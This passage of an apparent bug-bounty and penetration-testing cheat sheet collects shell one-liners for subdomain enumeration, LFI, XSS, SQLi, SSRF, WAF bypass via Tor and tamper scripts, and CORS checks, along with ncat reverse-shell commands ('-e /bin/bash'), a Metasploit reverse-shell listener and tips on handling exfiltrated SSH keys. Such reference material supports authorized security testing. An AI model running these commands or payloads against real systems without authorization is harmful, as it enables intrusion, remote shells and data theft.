subfinder -d redacted.com -all | anew subs.txt; shuffledns -d redacted.com -r resolvers.txt -w n0kovo_subdomains_huge.txt | anew subs.txt; dnsx -l subs.txt -r resolvers.txt | anew resolved.txt; naabu -l resolved.txt -nmap -rate 5000 | anew ports.txt; httpx -l ports .txt | anew alive.txt; katana -list alive.txt -silent -nc -jc -kf all -fx -xhr -ef woff,css,png,svg,jpg,woff2,jpeg,gif,svg -aff | anew urls.txt; nuclei -l urls.txt -es info,unknown -ept ssl -ss template-spray | anew nuclei.txt
```

---

**Subdomain enumeration:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
## Juicy Subdomains
subfinder -d target.com -silent | dnsx -silent | cut -d ' ' -f1  | grep --color 'api\|dev\|stg\|test\|admin\|demo\|stage\|pre\|vpn'

## from BufferOver.run
curl -s https://dns.bufferover.run/dns?q=.target.com | jq -r .FDNS_A[] | cut -d',' -f2 | sort -u 

## from Riddler.io

curl -s "https://riddler.io/search/exportcsv?q=pld:target.com" | grep -Po "(([\w.-]*)\.([\w]*)\.([A-z]))\w+" | sort -u 

## from RedHunt Labs Recon API
curl --request GET --url 'https://reconapi.redhuntlabs.com/community/v1/domains/subdomains?domain=<target.com>&page_size=1000' --header 'X-BLOBR-KEY: API_KEY' | jq '.subdomains[]' -r

## from nmap
nmap --script hostmap-crtsh.nse target.com

## from CertSpotter
curl -s "https://api.certspotter.com/v1/issuances?domain=target.com&include_subdomains=true&expand=dns_names" | jq .[].dns_names | grep -Po "(([\w.-]*)\.([\w]*)\.([A-z]))\w+" | sort -u

## from Archive
curl -s "http://web.archive.org/cdx/search/cdx?url=*.target.com/*&output=text&fl=original&collapse=urlkey" | sed -e 's_https*://__' -e "s/\/.*//" | sort -u

## from JLDC
curl -s "https://jldc.me/anubis/subdomains/target.com" | grep -Po "((http|https):\/\/)?(([\w.-]*)\.([\w]*)\.([A-z]))\w+" | sort -u

## from crt.sh
curl -s "https://crt.sh/?q=%25.target.com&output=json" | jq -r '.[].name_value' | sed 's/\*\.//g' | sort -u

## from ThreatMiner
curl -s "https://api.threatminer.org/v2/domain.php?q=target.com&rt=5" | jq -r '.results[]' |grep -o "\w.*target.com" | sort -u

## from Anubis
curl -s "https://jldc.me/anubis/subdomains/target.com" | jq -r '.' | grep -o "\w.*target.com"

## from ThreatCrowd
curl -s "https://www.threatcrowd.org/searchApi/v2/domain/report/?domain=target.com" | jq -r '.subdomains' | grep -o "\w.*target.com"

## from HackerTarget
curl -s "https://api.hackertarget.com/hostsearch/?q=target.com"

## from AlienVault
curl -s "https://otx.alienvault.com/api/v1/indicators/domain/tesla.com/url_list?limit=100&page=1" | grep -o '"hostname": *"[^"]*' | sed 's/"hostname": "//' | sort -u

## from Censys
censys subdomains target.com

## from subdomain center
curl "https://api.subdomain.center/?domain=target.com" | jq -r '.[]' | sort -u
```

---

**LFI:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
cat targets.txt | (gau || hakrawler || waybackurls || katana) |  grep "=" |  dedupe | httpx -silent -paths lfi_wordlist.txt -threads 100 -random-agent -x GET,POST -status-code -follow-redirects -mc 200 -mr "root:[x*]:0:0:"
```

---

**Open redirect:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
echo target.com | (gau || hakrawler || waybackurls || katana) | grep -a -i \=http | qsreplace 'http://evil.com' | while read host do;do curl -s -L $host -I | grep "http://evil.com" && echo -e "$host \033[0;31mVulnerable\n" ;done
```

```shell
cat subs.txt | (gau || hakrawler || waybackurls || katana) | grep "=" | dedupe | qsreplace 'http://example.com' | httpx -fr -title -match-string 'Example Domain'
```

```shell
echo "http://tesla.com" | waybackurls | httpx -silent -timeout 2 -threads 100 | gf redirect | anew
```

---

**SSRF:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
cat urls.txt | grep "=" | qsreplace "burpcollaborator_link" >> tmp-ssrf.txt; httpx -silent -l tmp-ssrf.txt -fr 
```

---

**XSS:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
file=$1; key="API_KEY"; while read line; do curl https://api.knoxss.pro -d target=$line -H "X-API-KEY: $key" -s | grep PoC; done < $file
```

```shell
cat domains.txt | (gau || hakrawler || waybackurls || katana) | grep -Ev "\.(jpeg|jpg|png|ico|gif|css|woff|svg)$" | uro | grep =  | qsreplace "<img src=x onerror=alert(1)>" | httpx -silent -nc -mc 200 -mr "<img src=x onerror=alert(1)>"
```

```shell
cat targets.txt | (gau || hakrawler || waybackurls || katana) | httpx -silent | Gxss -c 100 -p Xss | grep "URL" | cut -d '"' -f2 | sort -u | dalfox pipe
```

```shell
echo target.com | (gau || hakrawler || waybackurls || katana) | grep '=' |qsreplace '"><script>alert(1)</script>' | while read host do ; do curl -s --path-as-is --insecure "$host" | grep -qs "<script>alert(1)</script>" && echo "$host \033[0;31m" Vulnerable;done
```

```shell
cat urls.txt | grep "=" | sed 's/=.*/=/' | sed 's/URL: //' | tee testxss.txt ; dalfox file testxss.txt -b yours.xss.ht
```

```shell
cat subs.txt | awk '{print $3}'| httpx -silent | xargs -I@ sh -c 'python3 http://xsstrike.py -u @ --crawl'
```

```shell
echo http://testphp.vulnweb.com | waybackurls | gf xss | uro | qsreplace '"><img src=x onerror=alert(1);>' | freq 
```

---

**Hidden directories:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
dirsearch -l ips_alive --full-url --recursive --exclude-sizes=0B --random-agent -e 7z,archive,ashx,asp,aspx,back,backup,backup-sql,backup.db,backup.sql,bak,bak.zip,bakup,bin,bkp,bson,bz2,core,csv,data,dataset,db,db-backup,db-dump,db.7z,db.bz2,db.gz,db.tar,db.tar.gz,db.zip,dbs.bz2,dll,dmp,dump,dump.7z,dump.db,dump.z,dump.zip,exported,gdb,gdb.dump,gz,gzip,ib,ibd,iso,jar,java,json,jsp,jspf,jspx,ldf,log,lz,lz4,lzh,mongo,neo4j,old,pg.dump,phtm,phtml,psql,rar,rb,rdb,rdb.bz2,rdb.gz,rdb.tar,rdb.tar.gz,rdb.zip,redis,save,sde,sdf,snap,sql,sql.7z,sql.bak,sql.bz2,sql.db,sql.dump,sql.gz,sql.lz,sql.rar,sql.tar.gz,sql.tar.z,sql.xz,sql.z,sql.zip,sqlite,sqlite.bz2,sqlite.gz,sqlite.tar,sqlite.tar.gz,sqlite.zip,sqlite3,sqlitedb,swp,tar,tar.bz2,tar.gz,tar.z,temp,tml,vbk,vhd,war,xhtml,xml,xz,z,zip,conf,config,bak,backup,swp,old,db,sql,asp,aspx~,asp~,py,py~,rb~,php,php~,bkp,cache,cgi,inc,js,json,jsp~,lock,wadl -o output.txt
```

```shell
ffuf -c -w urls.txt:URL -w wordlist.txt:FUZZ -u URL/FUZZ -mc all -fc 500,502 -ac -recursion -v -of json -o output.json
```

---

**Search for sensitive files from Wayback**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
echo target.com | (gau || hakrawler || waybackurls || katana) | grep -color -E ".xls | \\. xml | \\.xlsx | \\.json | \\. pdf | \\.sql | \\. doc| \\.docx | \\. pptx| \\.txt| \\.zip| \\.tar.gz| \\.tgz| \\.bak| \\.7z| \\.rar"
```

---

**SQLi:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
cat subs.txt | (gau || hakrawler || katana || waybckurls) | grep "=" | dedupe | anew tmp-sqli.txt && sqlmap -m tmp-sqli.txt --batch --random-agent --level 5 --risk 3 --dbs &&
for i in $(cat tmp-sqli.txt); do ghauri -u "$i" --level 3 --dbs --current-db --batch --confirm; done
```

```shell
findomain -t http://testphp.vulnweb.com -q | httpx -silent | anew | waybackurls | gf sqli >> sqli ; sqlmap -m sqli --batch --random-agent --level 1
```

---

**Bypass WAF using TOR:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
sqlmap -r request.txt --time-sec=10 --tor --tor-type=SOCKS5 --check-tor --dbs --random-agent --tamper=space2comment
```

---

**CORS:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
echo target.com | (gau || hakrawler || waybackurls || katana) | while read url;do target=$(curl -s -I -H "Origin: https://evil.com" -X GET $url) | if grep 'https://evil.com'; then [Potentional CORS Found]echo $url;else echo Nothing on "$url";fi;done
```

---

**Prototype pollution:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
subfinder -d target.com -all -silent | httpx -silent -threads 100 | anew alive.txt && sed 's/$/\/?__proto__[testparam]=exploit\//' alive.txt | page-fetch -j 'window.testparam == "exploit"? "[VULNERABLE]" : "[NOT VULNERABLE]"' | sed "s/(//g" | sed "s/)//g" | sed "s/JS //g" | grep "VULNERABLE"
```

---

**Find JS files:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
cat target.txt | (gau || hakrawler || waybackurls || katana) | grep -i -E "\.js" | egrep -v "\.json|\.jsp" | anew js.txt
```

```shell
while read -r url; do
  if curl -s -o /dev/null -w "%{http_code}" "$url" | grep -q 200 && \
     curl -s -I "$url" | grep -iq 'Content-Type:.*\(text/javascript\|application/javascript\)'; then
    echo "$url"
  fi
done < urls.txt > js.txt
```

**Hidden params in JS:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
cat subs.txt | (gau || hakrawler || waybackurls || katana) | sort -u | httpx -silent -threads 100 | grep -Eiv '(.eot|.jpg|.jpeg|.gif|.css|.tif|.tiff|.png|.ttf|.otf|.woff|.woff2|.ico|.svg|.txt|.pdf)' | while read url; do vars=$(curl -s $url | grep -Eo "var [a-zA-Z0-9]+" | sed -e 's,'var','"$url"?',g' -e 's/ //g' | grep -Eiv '\.js$|([^.]+)\.js|([^.]+)\.js\.[0-9]+$|([^.]+)\.js[0-9]+$|([^.]+)\.js[a-z][A-Z][0-9]+$' | sed 's/.*/&=FUZZ/g'); echo -e "\e[1;33m$url\e[1;32m$vars";done
```

**Extract sensitive end-point in JS:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
cat main.js | grep -oh "\"\/[a-zA-Z0-9_/?=&]*\"" | sed -e 's/^"//' -e 's/"$//' | sort -u
```

---

**SSTI:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
for url in $(cat targets.txt); do python3 tplmap.py -u $url; print $url; done
```

```shell
echo target.com | gau --subs --threads 200 | httpx -silent -mc 200 -nc | qsreplace “aaa%20%7C%7C%20id%3B%20x” > fuzzing.txt && ffuf -ac -u FUZZ -w fuzzing.txt -replay-proxy 127.0.0.1:8080
```

---

**Scan IPs:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
cat my_ips.txt | xargs -L 100 shodan scan submit --wait 0
```

---

**Screenshots using Nuclei:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
nuclei -l target.txt -headless -t nuclei-templates/headless/screenshot.yaml -v
```

---

SQLmap Tamper Scripts – WAF bypass:

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
sqlmap -u 'http://www.site.com/search.cmd?form_state=1' --level=5 --risk=3 --tamper=apostrophemask,apostrophenullencode,base64encode,between,chardoubleencode,charencode,charunicodeencode,equaltolike,greatest,ifnull2ifisnull,multiplespaces,nonrecursivereplacement,percentage,randomcase,securesphere,space2comment,space2plus,space2randomblank,unionalltounion,unmagicquotes --no-cast --no-escape --dbs --random-agent
```

---

**Shodan CLI:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
shodan search Ssl.cert.subject.CN:"target.com" --fields ip_str | anew ips.txt
```

---

**Censys CLI:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
censys search "target.com" --index-type hosts | jq -c '.[] | {ip: .ip}' | grep -oE '[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+'
```

---

**Download JS files:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
## curl
mkdir -p js_files; while IFS= read -r url || [ -n "$url" ]; do filename=$(basename "$url"); echo "Downloading $filename JS..."; curl -sSL "$url" -o "downloaded_js_files/$filename"; done < "$1"; echo "Download complete."

## wget
sed -i 's/\r//' js.txt && for i in $(cat js.txt); do wget "$i"; done
```

---

**Filter only html/xml content-types for XSS:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
cat urls.txt | grep "=" | grep "?" | uro | httpx -ct -silent -nc | grep -i -E "text/html|application/xhtml+xml|application/xml|text/xml|image/svg+xml" | cut -d '[' -f 1 | anew xml_html.txt

## using curl
while read -r url; do
  if curl -s -o /dev/null -w "%{http_code}" "$url" | grep -q 200 && \
     curl -s -I "$url" | grep -iq 'Content-Type:.*text/\(html\|xml\)'; then
    echo "$url"
  fi
done < urls.txt > xml_html.txt
```

---

**Get favicon hash:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
curl https://favicon-hash.kmsec.uk/api/?url=https://test.com/favicon.ico | jq
```

---

**Find params using `x8`:**

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
subdomain -d target.com -silent -all -recursive | httpx -silent | sed -s 's/$/\//' | xargs -I@ sh -c 'x8 -u @ -w parameters.txt -o output.txt'
```

---

**Find reflected parameters for XSS –** [`xss0r`](https://raw.githubusercontent.com/xss0r/xssorRecon/refs/heads/main/reflection.py):

**[`^        back to one-liners        ^`](#7-one-liners-for-bug-bounty)**

```shell
python3 reflection.py urls.txt | grep "Reflection found" | awk -F'[?&]' '!seen[$2]++' | tee reflected.txt
```

---

## 8. Miscellaneous

Here you can find a bunch of random stuff.

**[`^        back to top        ^`](#overview)**

### 8.1 Useful Websites

* [jsonlint.com](https://jsonlint.com) – JSON validator and formatter.
* [base64decode.org](https://www.base64decode.org) – Base64 decode and encode.
* [urldecoder.org](https://www.urldecoder.org) – URL decode and encode.
* [bitly.com](https://bitly.com) – URL shortener.
* [pastebin.com](http://pastebin.com/) – pastebin.
* [getcreditcardnumbers.com](https://www.getcreditcardnumbers.com) – dummy credit card info.
* [offsec.tools](https://offsec.tools/) – collection of penetration testing tools.
* [github.com/mthcht/awesome-lists](https://github.com/mthcht/awesome-lists/tree/main) – huge collection of awesome security lists.

---

### cURL

**[`^        back to top        ^`](#overview)**

Download a file:

```shell
curl somesite.com/somefile.txt -o somefile.txt
```

Upload a file:

```shell
curl somesite.com/uploads/ -T somefile.txt
```

| Option | Description |
| --- | --- |
| -d | Sends the specified data in a POST request to the HTTP server |
| -H | Extra header to include in the request when sending HTTP to a server |
| -i | Include the HTTP response headers in the output |
| -k | Proceed and operate server connections otherwise considered insecure |
| -o | Write to file instead of stdout |
| -T | Transfers the specified local file to the remote URL, same as PUT method |
| -v | Make the operation more talkative |
| -x | Use the specified proxy (protocol://host:port) |
| -X | Specifies a custom request method to use when communicating with the HTTP server |

---

### Ncat

**[`^        back to top        ^`](#overview)**

Server set up a listener:

```shell
ncat -nvlp 9000

ncat -nvlp 9000 > received_data.txt

ncat -nvlp 9000 -e /bin/bash

ncat -nvlp 9000 -e /bin/bash --ssl

ncat -nvlp 9000 --ssl-cert crt.pem --ssl-key key.pem

ncat -nvlp 9000 --keep-open <<< "HTTP/1.1 200 OK\r\n\r\n"
```

Client connect to a remote host:

```shell
ncat -nv 192.168.8.5 9000

ncat -nv 192.168.8.5 9000 < sent_data.txt

ncat -nv 192.168.8.5 9000 -e /bin/bash

ncat -nv 192.168.8.5 9000 -e /bin/bash --ssl

ncat -nv 192.168.8.5 9000 --ssl-cert crt.pem --ssl-key key.pem
```

Check if connection to a specified TCP port (e.g., port 22 or 23) is possible:

```shell
for i in {0..255}; do ncat -nv "192.168.8.${i}" 9000 -w 2 -z 2>&1 | grep -Po '(?<=Connected\ to\ )[^\s]+(?=\.)'; done

for ip in $(cat ips.txt); do ncat -nv "${ip}" 9000 -w 2 -z 2>&1 | grep -Po '(?<=Connected\ to\ )[^\s]+(?=\.)'; done
```

---

#### Port Scanner

**[`^        back to top        ^`](#overview)**

One port:

```shell
nc -nvz 192.168.1.23 80
```

Port Range:

```shell
nc -vnz 192.168.1.23 0-1000
```

---

#### Send Files

**[`^        back to top        ^`](#overview)**

Server:

```shell
nc -lvp 1234 > file_name_to_save
```

Client:

```shell
nc -vn 192.168.1.33 1234 < file_to_send
```

---

#### Executing Remote Script

**[`^        back to top        ^`](#overview)**

Server:

```shell
nc -lvp 1234 -e ping.sh <IP>
```

Client:

```shell
nc -vn 192.168.1.33 1234
```

---

#### Chat with Encryption

**[`^        back to top        ^`](#overview)**

Server:

```shell
ncat -nlvp 8000 --ssl
```

Client:

```shell
ncat -nv 192.168.1.33 8000
```

---

#### Banner Grabbing

**[`^        back to top        ^`](#overview)**

Request:

```shell
nc target port
HTTP_Verb path http/version
Host: url
```

Response:

```shell
nc www.bla.com.br 80
HEAD / HTTP/1.0
Host: www.bla.com.br
```

---

#### HTTPS-OpenSSL

**[`^        back to top        ^`](#overview)**

If this site uses https you need to use openssl:

```shell
openssl s_client -quiet www.bla.com.br:443
```

---

#### Catch Shell

**[`^        back to top        ^`](#overview)**

Open the listener for catch a shell:

```shell
rlwrap nc -nlvp 4444
# or
nc -nlvp 4444
```

---

### multi/handler

**[`^        back to top        ^`](#overview)**

> [!NOTE]
> Find out more about PHP shells in project at [ghostpack-binaries/php-reverse-shell](https://github.com/kraloveckey/ghostpack-binaries/tree/main/php-reverse-shell).

Set up a listener (change the PAYLOAD, LHOST, and LPORT as necessary):

```shell
msfconsole -q

use exploit/multi/handler
set PAYLOAD windows/shell_reverse_tcp
set LHOST 192.168.8.185
set LPORT 9000
exploit
```

---

### ngrok

**[`^        back to top        ^`](#overview)**

Use [ngrok](https://ngrok.com/download) to give your local web server a public address, but do not expose the web server for too long if it is not properly hardened due to security concerns.

> [!TIP]
> Don't transfer any sensitive data over it if you do not trust it!

---

### Simple Web-Server

**[`^        back to top        ^`](#overview)**

Python web-server:

```shell
python3 -m http.server 8081
```

PHP web-server:

```shell
php -S 0.0.0.0:8081
```

---

### SSH

**[`^        back to top        ^`](#overview)**

Connect via ssh:

```shell
ssh -o StrictHostKeyChecking=no -T root@<host>
```

Create private and public keys with name `test`:

```shell
ssh-keygen -t rsa -b 4096 -f test
```

Sometimes, exfiltrated SSH keys will cause ugly errors, such as `Load key "id_rsa": error in libcrypto`. This can often be corrected
with simple cleanup.

```shell
dos2unix id_rsa
vim --clean id_rsa
chmod 400 id_rsa

# One line version
dos2unix id_rsa; vim --clean -c 'wq' id_rsa; chmod 400 id_rsa
```

Newer versions of SSH might complain about RSA as such. This can be corrected by adding the following to `~/.ssh/config`.

```shell
HostKeyAlgorithms +ssh-rsa
PubkeyAcceptedAlgorithms +ssh-rsa
```

---

### swaks

**[`^        back to top        ^`](#overview)**

Send email with [swaks](https://github.com/jetmore/swaks):

```shell
swaks -f ${MAIL_FROM} -t ${MAIL_TO} -s ${MAIL_SMTP} --auth-user=${MAIL_AUTH} --auth-password=${MAIL_PASS} -tlsc -p ${MAIL_PORT} --body ${EMAIL} --header "Subject: Bruteforce Report" --add-header "Content-Type: text/plain; charset=UTF-8" --h-From: '"Cloud Storage" <'${MAIL_FROM}'>'
```

Send fast test email with [swaks](https://github.com/jetmore/swaks):

```shell
swaks -f ${MAIL_FROM} -t ${MAIL_TO} -s ${MAIL_SMTP} -auth-user=${MAIL_AUTH}  --auth-password=${MAIL_PASS} -tlsc -p ${MAIL_PORT} --body "TEST" --header "Subject: Mail Test"
```

---

### xfreerdp

**[`^        back to top        ^`](#overview)**

Simple user enumeration for Windows Target (kerberos based):

```shell
xfreerdp /v:<target_ip> -sec-nla /u:""
xfreerdp /v:192.168.0.32 -sec-nla /u:""
```

Login:

```shell
xfreerdp /u:<user> /g:<domain> /p:<pass> /v:<target_ip>
xfreerdp /u:administrator /g:grandbussiness /p:bla /v:192.168.1.34
```

---

### Additional References

**[`^        back to top        ^`](#overview)**

Credits to the authors!

* [book.hacktricks.xyz](https://book.hacktricks.xyz/welcome/readme)
* [infosecmatter.com/bug-bounty-tips](https://www.infosecmatter.com/bug-bounty-tips)
* [pentestbook.six2dez.com](https://pentestbook.six2dez.com)
